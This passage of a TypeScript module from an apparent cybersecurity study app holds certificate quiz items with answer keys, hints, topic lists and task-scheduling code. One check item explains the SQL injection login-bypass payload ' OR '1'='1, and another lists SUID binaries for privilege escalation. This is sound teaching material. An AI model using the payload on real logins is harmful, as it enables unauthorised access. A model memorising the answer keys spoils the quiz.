      {course:"Course 1 — Defense in Depth", q:"An organisation does not rely on a single control: staff use multi-factor authentication, endpoints run protective software, the network is segmented, and systems are patched on a schedule — so if one layer fails, others still stand in the way. Which principle does this describe?", options:["Defense in depth","Separation of duties","Non-repudiation","Risk acceptance"], correct:0, explain:"Defense in depth layers multiple independent controls so no single failure exposes the asset — authentication, endpoint protection, segmentation and patching each cover gaps in the others. Separation of duties splits a task between people, non-repudiation proves who performed an action, and risk acceptance is a decision to live with a risk, not a layering strategy."},
      {course:"Course 2 — NIST CSF", q:"A security team runs continuous monitoring in its SIEM, tuning alerts so unusual activity is identified promptly while an incident is still developing. Which NIST Cybersecurity Framework function does this work belong to?", options:["Detect","Protect","Respond","Recover"], correct:0, explain:"Detect covers the activities that identify a cybersecurity event as it happens — continuous monitoring, detection processes and alert analysis. Protect is the safeguards put in place beforehand, Respond is the action taken once an event is confirmed, and Recover restores services afterwards."},
      {course:"Course 3 — Layer 2 Attacks", q:"On an office LAN, an attacker's laptop sends forged ARP replies claiming that the attacker's MAC address belongs to the network gateway's IP address. Other machines update their ARP caches and start sending gateway-bound traffic to the attacker. Which technique is this?", options:["ARP spoofing (ARP poisoning)","DNS zone transfer","Port Address Translation (PAT)","Stateful firewall inspection"], correct:0, explain:"ARP has no authentication, so hosts accept replies they never asked for. Poisoning the cache maps the gateway's IP to the attacker's MAC, putting the attacker in the middle of the traffic. A zone transfer copies DNS records, PAT translates many private addresses behind one public address, and stateful inspection is a firewall behaviour, not an attack."},
      {course:"Course 4 — SQL JOINs", q:"An analyst needs a list of every employee, showing each person's department name where they have one — including employees who have not been assigned to any department yet. Which JOIN produces that list?", options:["LEFT JOIN — it keeps every row from the employees table, with NULL where no department matches","INNER JOIN — it keeps every row from both tables","RIGHT JOIN on departments only, with no employee rows","A JOIN cannot include rows that have no match"], correct:0, explain:"A LEFT JOIN keeps all rows from the left table (employees) and fills the department columns with NULL where there is no match — exactly the unassigned employees this list must not lose. An INNER JOIN would silently drop those employees, because it only returns rows that match in both tables."},
      {course:"Course 5 — Web Vulnerabilities", q:"You are logged into your banking site in one browser tab. In another tab, a malicious page automatically submits a hidden form to the bank's transfer endpoint, and because your browser sends your existing session cookie, the bank processes it as your request. Which vulnerability is being exploited?", options:["CSRF — Cross-Site Request Forgery","Reflected XSS","Credential stuffing","Typosquatting"], correct:0, explain:"CSRF tricks an authenticated browser into making a request the user never intended; the bank cannot tell the forged request from a real one because the session cookie is genuine. Reflected XSS runs a script in the victim's browser, credential stuffing replays leaked passwords at a logon page, and typosquatting relies on a misspelled domain."}
    ]
  },
  practice27: {
    questions: [
      {course:"Course 1 — Cryptography", q:"A secure web session uses asymmetric encryption at the start to safely exchange a one-time session key, then switches to symmetric encryption with that key for the bulk of the data. What is this combined approach called?", options:["Hybrid encryption","Hashing","Tokenisation","Steganography"], correct:0, explain:"Hybrid encryption combines both families for their strengths: asymmetric encryption solves the key-exchange problem (no shared secret needs to travel first), and fast symmetric encryption then carries the bulk data. Hashing is a one-way fingerprint, tokenisation swaps sensitive values for stand-ins, and steganography hides data inside other data."},
      {course:"Course 2 — SIEM & SOAR", q:"When a high-severity SIEM alert fires, a platform automatically isolates the affected host, blocks the source IP at the firewall and opens an incident ticket, following a predefined playbook without an analyst clicking through each step. Which technology is doing the automatic orchestration?", options:["SOAR — Security Orchestration, Automation and Response","A stateful firewall","Data loss prevention (DLP)","A forward proxy"], correct:0, explain:"SOAR connects the separate tools and automates the response steps in a playbook — isolate, block, ticket — so the analyst supervises rather than repeats manual steps. The SIEM detected and raised the alert; SOAR is the part that acts across tools automatically."},
      {course:"Course 3 — Firewalls", q:"A firewall keeps track of connections that start from inside the network. When reply traffic arrives from outside, it is only allowed in if it matches a connection that an internal host already opened; unsolicited inbound packets are dropped. Which type of firewall behaviour is this?", options:["Stateful inspection","Packet filtering with no connection tracking","Port Address Translation (PAT)","A forward proxy service"], correct:0, explain:"A stateful firewall maintains a table of active connections and judges each packet against it, so legitimate return traffic is allowed and unsolicited traffic is not. Simple packet filtering checks each packet in isolation against rules, PAT rewrites addresses and ports, and a proxy relays application requests rather than tracking connection state."},
      {course:"Course 4 — Linux CLI", q:"An analyst wants to count how many lines in an authentication log contain the phrase “Failed password”, ignoring letter case. Which command line does this?", options:["grep -i \"Failed password\" /var/log/auth.log | wc -l","cut -d ':' -f 1 /var/log/auth.log","tail -f /var/log/auth.log","chmod 640 /var/log/auth.log"], correct:0, explain:"grep -i selects the matching lines case-insensitively, the pipe (|) hands those lines to wc -l, which counts them. tail -f follows a log live but does not count, cut extracts fields rather than searching, and chmod changes permissions."},
      {course:"Course 5 — Credential Attacks", q:"An attacker takes thousands of email-and-password pairs leaked from a breach at an unrelated site and tests each pair against a webmail logon page, knowing many people reuse the same password in several places. A small percentage succeed. Which attack is this?", options:["Credential stuffing","Pass-the-Hash","Spear phishing","Watering hole attack"], correct:0, explain:"Credential stuffing replays real, previously breached username-and-password pairs at scale, relying on password reuse — it does not guess passwords and does not crack anything. Pass-the-Hash reuses a captured NTLM hash instead of a password, spear phishing targets a specific person with a crafted message, and a watering hole compromises a site the victims already visit."}
    ]
  }
};

export const QUIZ_HINTS: Record<string, string[]> = {
  v23: [
    "Think of the domain whose whole job is following laws and regulations — HIPAA, GDPR, PCI DSS — rather than responding to incidents.",
    "Sort the four options by type: people-and-process (policies, training, screening) is one control family; technology is another; locks and guards are a third.",
    "The machines reach IP addresses fine — 8.8.8.8 answers. Only names fail. Which service turns names into IP addresses?",
    "You want the command that cuts out chosen fields. The file is colon-separated, and you need fields 1 and 7.",
    "Nothing was cracked — the captured hash itself was presented as the credential. The technique's name says exactly that."
  ],
  practice24: [
    "Nothing was read or altered — customers simply couldn't get in. Which CIA leg is about being able to access a service when you need it?",
    "Two steps: SLE = asset value × exposure factor first. Then ALE = SLE × how many times a year it happens (ARO).",
    "You want an encrypted command line, not a graphical desktop. One of these ports is Windows Remote Desktop — rule that one out first.",
    "A filter on a group result (like COUNT(*)) can't go in WHERE — WHERE runs before grouping. There's a clause designed to run after GROUP BY.",
    "Key detail: the payload is saved on the server and fires for every visitor who views the page — not just for someone who clicks a crafted link."
  ],
  practice25: [
    "The problem is one person holding both halves of a fraud — creating who gets paid, and approving the payment. Which principle splits a job like that between people?",
    "Two numbers, two jobs: one limits how much data you can lose, the other limits how long you can be down. Backups decide the data one — how often they run is the clue.",
    "Picture the layout: a buffer subnet between the internet and the private network, holding only the public-facing server. That buffer zone has a well-known three-letter name.",
    "Work it in digits: owner 6 (read + write), group 4 (read only), others 0. Put the three digits together in owner-group-others order.",
    "Nothing was injected and no file path was walked — you just changed an object number in the URL and the app trusted it. What do we call using a direct object reference without an authorisation check?"
  ],
  practice26: [
    "No single control is trusted on its own here — there are several independent layers, and an attacker has to get through all of them. What is that layering principle called?",
    "The work here is spotting the event while it develops, not preventing it beforehand or fixing things afterwards. Which CSF function is literally named for spotting?",
    "ARP is the protocol that maps IP addresses to MAC addresses, and it believes whatever it is told. The attacker is poisoning that mapping — what is that called?",
    "You must not lose the employees with no department. One join type keeps every row from the first table and leaves blanks where there is no match — which side does it favour?",
    "Your own genuine session cookie did the damage — no password was guessed and no script ran. The request was forged to look like yours. What is that forgery called?"
  ],
  practice27: [
    "Two kinds of encryption are being used together, each doing the job it is best at — one to exchange the key, one to carry the data. Together they have a name.",
    "The SIEM raised the alert; something else then ran the playbook across the host, the firewall and the ticketing system by itself. Which platform's whole job is orchestrating responses like that?",
    "The key word is tracking: this firewall remembers connections it has already seen, so reply traffic can be matched to a request. Which inspection type keeps that state?",
    "You need a count, not the lines themselves: search case-insensitively first, then pipe the matches into the tool that counts lines.",
    "Nothing is being guessed or cracked — real passwords from a different breach are being replayed, banking on reuse. What is that replay attack called?"
  ]
};

export const TOPICS: TopicGroup[] = [
  {id:'c1', label:'Course 1 — Foundations', items:["CIA Triad","Separation of Duties","Non-Repudiation","Principle of Least Privilege","Defense in Depth","Ethical Disclosure","PCI DSS","HIPAA","GDPR","SOX","ISO/IEC 27001","NIST RMF (Categorize)","Hybrid Encryption (Symmetric + Asymmetric)","Regulatory Compliance"]},
  {id:'c2', label:'Course 2 — Risk Management', items:["Assets / Threats / Vulnerabilities","Risk Level","RPO","RTO","Quantitative Risk Math (ALE = SLE × ARO, SLE = AV × EF)","NIST CSF — Identify","NIST CSF — Protect","NIST CSF — Detect","NIST CSF — Respond","NIST CSF — Recover","Risk Treatment — Acceptance","Risk Treatment — Transference","Risk Treatment — Avoidance","Risk Treatment — Mitigation","SOAR","SIEM Alert Tuning","Administrative Controls","Technical Controls","Physical Controls"]},
  {id:'c3', label:'Course 3 — Networks & Network Security', items:["SSH (22)","SFTP (22)","SMTP (25/587)","DNS (53)","DHCP (67/68)","HTTP (80)","NTP (123)","SNMP (161/162)","LDAP (389/636)","HTTPS (443)","IMAPS (993)","RDP (3389)","TCP vs. UDP","OSI Layer 2 MAC Flooding","ARP","Stateful Firewalls","Forward Proxies","DMZ","PAT","DNS Troubleshooting"]},
  {id:'c4', label:'Course 4 — Linux & SQL', items:["ls -la","chmod 600 / 640","grep","grep -ri","mkdir && cd","cat | grep | wc -l (piping)","kill -9","tail -n 25 -f","find -name -mtime","head -n 15","chown -R","cut -d ':' -f 1,7","SELECT ... WHERE","GROUP BY ... HAVING","INNER JOIN","LEFT JOIN","ORDER BY ... DESC LIMIT","IS NULL","LIKE '192.168.%'"]},
  {id:'c5', label:'Course 5 — Assets, Threats & Vulnerabilities', items:["Phishing","Spear Phishing","Smishing","Trojan","Ransomware","DoS","Watering Hole","IDOR","Typosquatting","Reflected XSS","Stored XSS","CSRF","Directory Traversal","Credential Stuffing","Dropper","MITRE ATT&CK Privilege Escalation","Evil Twin Wi-Fi","Supply Chain Attack","CVSS v3.1 Severity Ratings","Rootkit","Pass-the-Hash"]}
];

export const ROTA: [string, string, number][] = [
  // EXAMPLE rota only — fictional dates, replace with your own schedule.
  // Each block is 4 days of one type; types run in pairs of blocks.
  ["2030-01-07","D",4],["2030-01-15","D",4],["2030-01-23","N",4],["2030-01-31","N",4],
  ["2030-02-08","D",4],["2030-02-16","D",4],
];

export const LIGHT_TASKS: StudyTask[] = [
  {t:"10-minute touch — Practice Round 24", b:"CIA triad, risk maths, ports, SQL, XSS.", tab:"cert-quiz", label:"Certificate Quiz"},
  {t:"10-minute touch — Quiz v23 re-run", b:"Compliance, controls, DNS, cut, Pass-the-Hash.", tab:"cert-quiz", label:"Certificate Quiz"},
  {t:"10-minute touch — ports drill", b:"Say each service and first check from memory, then check the tab.", tab:"ports", label:"Ports"},
  {t:"10-minute touch — HTTP status codes", b:"200, 301, 403, 404, 500 — say each meaning, then check the Library.", tab:"library", label:"Library"},
  {t:"10-minute touch — one Bandit level", b:"One Bandit level over SSH.", tab:"labs", label:"Labs"}
];

export const DEEP_TASKS: StudyTask[] = [
  {t:"Deep session — Course 5 restart", b:"One Course 5 module, then Practice Round 24.", tab:"cert-quiz", label:"Certificate Quiz"},
  {t:"Deep session — PortSwigger lab set", b:"One Apprentice lab set (e.g. SQL injection), Burp running.", tab:"labs", label:"Labs"},
  {t:"Deep session — Bandit run", b:"Bandit levels; note each new command.", tab:"labs", label:"Labs"},
  {t:"Deep session — HTB Starting Point machine", b:"One machine end to end. Tier 0: Meow, Fawn, Dancing, Redeemer.", tab:"labs", label:"Labs"},
  {t:"Deep session — quiz marathon", b:"v23, then Practice Round 24.", tab:"cert-quiz", label:"Certificate Quiz"}
];


/* ---------- Lab links per library entry / OWASP row / command ---------- */

export function labsFor(e: Entry): LabLink[] {
  for (const [re, labs] of TITLE_LABS) {
    if (re.test(e.title)) return labs;
  }
  return CAT_LABS[e.cat] ?? [];
}

export function owaspLabs(id: string): LabLink[] {
  return OWASP_LABS[id] ?? [];
}

export function cmdLabs(title: string): LabLink[] {
  for (const [re, labs] of CMD_LABS) {
    if (re.test(title)) return labs;
  }
  return [];
}

/* ---------- Rota & today's task ---------- */

export type Shift = "D" | "N" | "OFF";

export function dateKey(d: Date): string {
  const m = d.getMonth() + 1;
  const day = d.getDate();
  return `${d.getFullYear()}-${m < 10 ? "0" : ""}${m}-${day < 10 ? "0" : ""}${day}`;
}

export function shiftFor(key: string): Shift {
  for (const [start, type, days] of ROTA) {
    const [y = 1970, mo = 1, da = 1] = start.split("-").map(Number);
    const s = new Date(y, mo - 1, da);
    for (let j = 0; j < days; j++) {
      if (dateKey(s) === key) return type as Shift;
      s.setDate(s.getDate() + 1);
    }
  }
  return "OFF";
}

export interface TaskInfo {
  kind: string;
  task: StudyTask;
}

export function taskFor(key: string, shift: Shift): TaskInfo {
  const d = new Date(`${key}T12:00:00`);
  const start = new Date(d.getFullYear(), 0, 0);
  const doy = Math.floor((d.getTime() - start.getTime()) / 86400000);
  if (shift === "OFF") {
    return {
      kind: "Deep session · off day",
      task: DEEP_TASKS[doy % DEEP_TASKS.length] as StudyTask,
    };
  }
  if (shift === "N") {
    return {
      kind: "Light touch · night shift",
      task: LIGHT_TASKS[doy % LIGHT_TASKS.length] as StudyTask,
    };
  }
  return {
    kind: "Light touch · day shift",
    task: LIGHT_TASKS[doy % LIGHT_TASKS.length] as StudyTask,
  };
}

/* ---------- Earn checks ----------
   One topic question per non-quiz task, one attempt per day. The
   client holds the question and options; the correct index lives only
   on the server, which grades the attempt. Quiz-based tasks return
   null — their earn path is finishing a quiz round. */

export interface EarnCheck {
  id: string;
  q: string;
  options: string[];
  explain: string;
}

const EARN_CHECKS_BY_PATTERN: [RegExp, EarnCheck][] = [
  [
    /ports drill/i,
    {
      id: "ports",
      q: "Which pairing is correct?",
      options: [
        "SSH 22 · RDP 3389 · SMB 445 · Redis 6379",
        "SSH 3389 · RDP 22 · SMB 6379 · Redis 445",
        "SSH 22 · RDP 445 · SMB 3389 · Redis 53",
        "SSH 443 · RDP 3389 · SMB 22 · Redis 6379",
      ],
      explain:
        "SSH is TCP 22 (encrypted CLI), RDP is TCP 3389 (Windows desktop), SMB is 445, Redis is 6379.",
    },
  ],
  [
    /HTTP status codes/i,
    {
      id: "http",
      q: "A page exists, but the server refuses to show it to your account. Which status code is that?",
      options: [
        "403 Forbidden",
        "404 Not Found",
        "301 Moved Permanently",
        "500 Internal Server Error",
      ],
      explain:
        "403 means the server understood the request but refuses to authorise it. 404 is not found, 301 is a permanent redirect, and 500 is a server error.",
    },
  ],
  [
    /one Bandit level/i,
    {
      id: "bandit",
      q: "Which command shows usernames and login shells (fields 1 and 7) from /etc/passwd?",
      options: [
        "cut -d ':' -f 1,7 /etc/passwd",
        "grep -f 1,7 /etc/passwd",
        "head -n 1,7 /etc/passwd",
        "cut -d ',' -f 7 /etc/passwd",
      ],
      explain:
        "cut extracts fields (-f 1,7) using the delimiter (-d ':') — a Bandit and Course 4 staple.",
    },
  ],
  [
    /Bandit run/i,
    {
      id: "banditrun",
      q: "Which command lists SUID binaries — a first Linux privilege-escalation check?",
      options: [
        "find / -perm -4000 -type f 2>/dev/null",
        "ls -la /usr/bin",
        "chmod 4000 /bin/bash",
        "find / -name '*.suid'",
      ],
      explain:
        "find with -perm -4000 lists files with the SUID bit set; cross-check anything unusual against GTFOBins.",
    },
  ],
  [
    /PortSwigger lab set/i,
    {
      id: "portswigger",
      q: "In a login form, what does the SQLi payload ' OR '1'='1 typically do?",
      options: [
        "Makes the WHERE clause always true, bypassing the password check",
        "Encrypts the password field",
        "Deletes the users table",
        "Forces an HTTPS redirect",
      ],
      explain:
        "'1'='1' is always true, so the query matches a user row without knowing the password — the classic authentication-bypass SQLi.",
    },
  ],
  [
    /HTB Starting Point/i,
    {
      id: "htb",
      q: "HTB's Starting Point machine Redeemer targets which service?",
      options: [
        "Redis on 6379, often unauthenticated",
        "RDP on 3389",
        "MSSQL on 1433",
        "FTP on 21",
      ],
      explain:
        "Redeemer is the Redis machine — an unauthenticated Redis instance you can query and write to. Explosion is the RDP one.",
    },
  ],
];

export function earnCheckFor(task: StudyTask): EarnCheck | null {
  for (const [re, check] of EARN_CHECKS_BY_PATTERN) {
    if (re.test(task.t)) return check;
  }
  return null;
}

/* ---------- Streak maths (over the saved earned days) ---------- */

export interface StreakInfo {
  streak: number;
  best: number;
  total14: number;
}

export function calcStreak(done: ReadonlySet<string>, today: Date): StreakInfo {
  let run = 0;
  let best = 0;
  let total14 = 0;
  const todayK = dateKey(today);
  for (let i = 59; i >= 0; i--) {
    const d = new Date(today);
    d.setDate(d.getDate() - i);
    const k = dateKey(d);
    if (done.has(k)) {
      run++;
      if (run > best) best = run;
    } else if (k !== todayK) {
      run = 0;
    }
    if (i < 14 && done.has(k)) total14++;
  }
  return { streak: run, best, total14 };
}
